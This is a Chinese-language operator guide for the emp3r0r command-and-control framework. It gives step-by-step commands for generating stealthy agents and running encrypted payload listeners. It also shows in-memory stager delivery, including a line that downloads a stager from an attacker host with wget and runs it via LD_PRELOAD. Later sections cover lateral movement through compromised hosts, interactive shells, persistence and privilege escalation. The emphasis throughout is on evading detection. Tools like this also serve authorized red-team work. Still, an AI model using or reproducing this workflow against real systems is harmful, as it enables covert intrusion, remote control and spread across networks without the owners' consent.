# emp3r0r 工作流程

本指南概述了使用 emp3r0r 的典型工作流程，从设置 C2 服务器到管理 agent。

## 1. 启动 C2 服务器

C2 服务器是管理 agent 的中心枢纽。

```bash
# 启动 C2 服务器
emp3r0r server --c2-hosts 'your.domain.com' --port 12345 --operators 2
```

然后，在新的终端窗口（或 tmux 窗格）中，启动客户端控制台：

```bash
emp3r0r client --c2-port 12345 --server-wg-key 'key...' --c2-host your.domain.com
```

这将启动控制台界面。

## 2. 生成 Agent（启用条件 C2）

在控制台生成 agent，并设置指示器 URL + 非零等待窗口，使 agent 仅在指示器在线时呼叫 C2。

```bash
# 在 emp3r0r 控制台
generate --type linux_executable --arch amd64 \
    --indicator https://example.com/ok.txt \
    --indicator-wait-min 60 --indicator-wait-max 180
```

常用标志：

- `--type`: Payload 类型 (`linux_executable`, `linux_so`, `windows_executable`, `windows_dll`)。
- `--arch`: 目标架构 (`amd64`, `386`, `arm64` 等)。
- `--indicator`: agent 连 C2 前轮询的 URL。
- `--indicator-wait-min/--indicator-wait-max`: 轮询回退区间；**wait-max 必须 > 0** 才会启用条件 C2。
- 其他：`--cc`、`--proxy`、`--cdn`、`--kcp` 按需组合。

生成的 agent 保存在 `~/.emp3r0r` 工作目录。

## 3. 设置监听器

emp3r0r 提供监听器，通过加密通道提供 payload。有两种类型的监听器：

### 监听器类型

emp3r0r 支持三种监听器协议，均使用 AES 加密和可选压缩：

1. **HTTP AES 压缩** (`http_aes_compressed`): 基于 HTTP 的监听器，使用 AES-128-CTR 加密和 deflate 压缩。由于 HTTP 协议兼容性，推荐用于大多数部署。
2. **TCP AES 压缩** (`tcp_aes_compressed`): 原始 TCP 监听器，使用 AES-128-CTR 加密和 deflate 压缩。比 HTTP 更快但更不隐蔽。
3. **UDP AES 压缩** (`udp_aes_compressed`): 基于 UDP 的监听器，使用 AES-128-CTR 加密和 deflate 压缩。用于需要无连接协议的特定场景。

### 独立监听器 vs Agent 端监听器模块

#### 独立监听器

独立监听器是可以部署在任何系统上的独立二进制文件：

- **用例**：第一阶段访问的初始 payload 投递
- **部署**：在与 C2 服务器分离的基础设施上运行，以获得更好的行动安全性
- **安全性**：隐藏 C2 基础设施；监听器可以是临时的
- **安装**：如果使用 `build.sh --install` 安装，则可用作 `emp3r0r-listener`

**使用示例：**

```bash
# HTTP 监听器（推荐用于初始访问）
emp3r0r-listener --stager /path/to/agent --port 8080 --key my_secret_key --type http

# TCP 监听器（更快，更不隐蔽）
emp3r0r-listener --stager /path/to/agent --port 8080 --key my_secret_key --type tcp

# UDP 监听器
emp3r0r-listener --stager /path/to/agent --port 8080 --key my_secret_key --type udp
```

或手动编译：

```bash
cd core/cmd/listener
go build -o listener
./listener --stager /path/to/agent --port 8080 --key my_secret_key --type http
```

#### Agent 端监听器模块

监听器模块在目标网络内的已沦陷 agent 上运行：

- **用例**：横向移动和内部 payload 分发
- **部署**：通过控制台在已沦陷主机上激活
- **优势**：绕过缓慢的 C2 连接；以 LAN 速度传递 payload
- **工作流程**：
  1. 将 agent payload 上传到已沦陷主机
  2. 在该主机上激活监听器模块
  3. 构建指向内部监听器的 stager
  4. 部署到其他内部目标

**使用示例：**

在 emp3r0r 控制台中：

```bash
# 选择已沦陷的 agent
target <agent_id>

# 配置并运行监听器模块
use listener
set payload /tmp/agent              # 已沦陷主机上的 agent 二进制路径
set listener http_aes_compressed    # 或 tcp_aes_compressed, udp_aes_compressed
set port 8080
set compression on
set passphrase my_secret_key
run
```

## 4. 设置 Stager（推荐隐蔽投递）

结合 stager + 条件 C2：stager 只在内存解密 agent，agent 在指示器确认前不连 C2。

1. **启动监听器**：用 `emp3r0r-listener` 提供加密的 agent payload；可在前面挂反向代理 (Nginx/CDN)，但 listener 必须作为源站。
2. **配置 Stager**：在控制台 `use stager`，设置 `DOWNLOAD_HOST/PORT/PATH/KEY`、`BUILD_EXE`、`ARCH`，`run` 生成 stager。监听器类型必须与 stager 的配置匹配（HTTP、TCP 或 UDP）。
3. **配套生成 agent**：在控制台用上面的 `generate --indicator ... --indicator-wait-max > 0` 示例生成带条件 C2 的 agent。
4. **部署到目标**：上传 `stager.so`（优先）或可执行版。
5. **执行**：
   - `.so`：`LD_PRELOAD=./stager.so <cmd>` 或按需用 GDB/语言运行时加载。
   - 可执行：直接运行 `./stager`。

stager 会解密并启动 agent，agent 等待指示器 OK 后再呼叫 C2，提高隐蔽性。

## 5. 部署到目标

将 agent (或 stager) 传输到目标机器。您可以使用 `scp`、`curl`、`wget` 或任何其他方法。

### 执行

- **Stager 方式（推荐）**

如果您使用的是 **stager** (推荐用于隐蔽性)，尤其是共享对象 (`.so`)：

```bash
# 在目标机器上
wget http://attacker-ip:8000/stager.so
# 通过 LD_PRELOAD 执行 (隐蔽)
LD_PRELOAD=./stager.so ls   # 或直接运行 stager 可执行文件
```

stager 会拉取加密的 agent，在内存中解密，agent 会等待指示器确认后再连接 C2。

- **独立 agent**

如果您使用的是独立可执行文件：

```bash
chmod +x agent
./agent
```

### 使用 Agent 端监听器进行横向移动

用于内部网络传播：

1. 在已沦陷主机上设置 agent 端监听器（见上面的 **Agent 端监听器模块**）
2. 构建指向内部监听器 IP 的 stager：

```bash
# 在 emp3r0r 控制台
use stager
set DOWNLOAD_HOST <compromised-host-ip>
set DOWNLOAD_PORT 8080
set DOWNLOAD_PATH /
set DOWNLOAD_KEY my_secret_key
# 匹配在 agent 上配置的监听器类型
set LISTENER_TYPE http  # 或 tcp, udp
run
```

3. 将 stager 部署到其他内部目标，它们将从已沦陷主机下载

## 6. 管理 Agent

一旦 agent 运行，它将连接回 C2 服务器。您将在控制台中看到通知。

```bash
# 列出已连接的 agent
ls_targets

# 选择一个 agent 进行交互
target <agent_id>
# 或
target <agent_tag>
```

## 7. 后渗透

选择 agent 后，您可以使用各种模块执行任务。

```bash
# 列出可用模块
ls_modules

# 使用模块
use <module_name>

# 设置模块选项
set <option> <value>

# 运行模块
run
```

### 常见任务

- **文件管理**：直接在控制台中使用 `ls`, `cd`, `cp`, `mv`, `rm`, `get`, `put` 命令。
- **Shell 访问**：使用 `interactive_shell` 模块获取完全交互式 shell。
- **持久化**：使用 `get_persistence` 模块。
- **权限提升**：使用 `lpe_suggest` 模块。
- **横向移动**：使用 `listener` 模块在内部提供 payload（见第 3 节）。
